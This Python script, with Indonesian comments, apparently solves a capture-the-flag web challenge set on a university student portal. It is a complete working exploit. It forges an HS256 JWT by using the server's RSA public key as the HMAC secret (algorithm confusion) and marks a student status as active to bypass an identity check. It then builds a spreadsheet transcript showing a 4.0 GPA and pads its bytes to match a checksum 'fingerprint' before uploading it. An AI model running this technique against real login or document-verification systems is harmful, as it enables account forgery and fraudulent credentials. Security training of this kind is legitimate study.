#!/usr/bin/env python3
import io, re, time, sys
import requests, jwt
from openpyxl import Workbook

BASE = "https://103-93-133-165.sslip.io"

s = requests.Session()
s.get(BASE + "/", timeout=10)

# 1) Ambil RSA public key
pem = s.get(BASE + "/sso/public-key", timeout=10).content
m = re.search(rb"-----BEGIN PUBLIC KEY-----(.+?)-----END PUBLIC KEY-----", pem, re.S)
assert m, "public key tidak ditemukan"
# _hmac_key = base64.b64encode(DER) = body PEM tanpa newline
hmac_key = re.sub(rb"\s+", b"", m.group(1))

# 2) Forge JWT HS256 dengan status="aktif"
now = int(time.time())
claims = {
    "sub": "gibranto",
    "nama": "Gibranto Rakabuming Raka",
    "nim": "21/478312/EK/23409",
    "status": "aktif",           # <-- bypass identity.active
    "iss": "sso-ugm",
    "aud": "portal-mapres",
    "iat": now,
    "exp": now + 3600,
}
token = jwt.encode(claims, hmac_key, algorithm="HS256")
s.cookies.set("portal_token", token)

# 3) Ambil target fingerprint
r = s.get(BASE + "/pendaftaran", timeout=10)
print("[*] /pendaftaran ->", r.status_code)
mm = re.search(r"Fingerprint target</dt>\s*<dd>\s*(\d+)\s*</dd>", r.text)
assert mm, "target fingerprint tidak ditemukan (cek dokumen/identitas di HTML)"
target = int(mm.group(1))
print("[*] target fingerprint:", target)

# 4) Bangun XLSX valid sesuai syarat verify_transcript
wb = Workbook()
ws = wb.active
ws.title = "Transkrip"
ws["B5"]  = "Gibranto Rakabuming Raka"
ws["B6"]  = "21/478312/EK/23409"
ws["B16"] = "Semester 6"
c = ws["E18"]
c.value = 4.0
c.number_format = "0.00"   # wajib: "0.00"
buf = io.BytesIO()
wb.save(buf)
raw = bytearray(buf.getvalue())

S = sum(raw)
D = target - S
print(f"[*] sum XLSX={S}, D={D}")
if D < 0:
    print("[!] D negatif — perlu turunin sum, kasus tak terduga.")
    sys.exit(1)

# 5) Padding setelah EOCD: 0xFF * k + remainder
raw += b"\xff" * (D // 255) + bytes([D % 255])
assert sum(raw) == target
print(f"[*] ukuran akhir={len(raw)} (<= 204800), sum={sum(raw)}")
assert len(raw) <= 200 * 1024, "file > 200KB"

# 6) Upload
files = {
    "transcript": (
        "transkrip.xlsx",
        bytes(raw),
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
    )
}
r = s.post(BASE + "/pendaftaran", files=files, timeout=15)
print("[*] POST /pendaftaran ->", r.status_code)

fl = re.search(r"<code>\s*([^<]+?)\s*</code>", r.text)
if fl:
    print("[+] FLAG:", fl.group(1))
else:
    # dump hasil verifikasi buat debug
    m2 = re.search(r'<section class="card result.*?</section>', r.text, re.S)
    print(m2.group(0) if m2 else r.text[-1500:])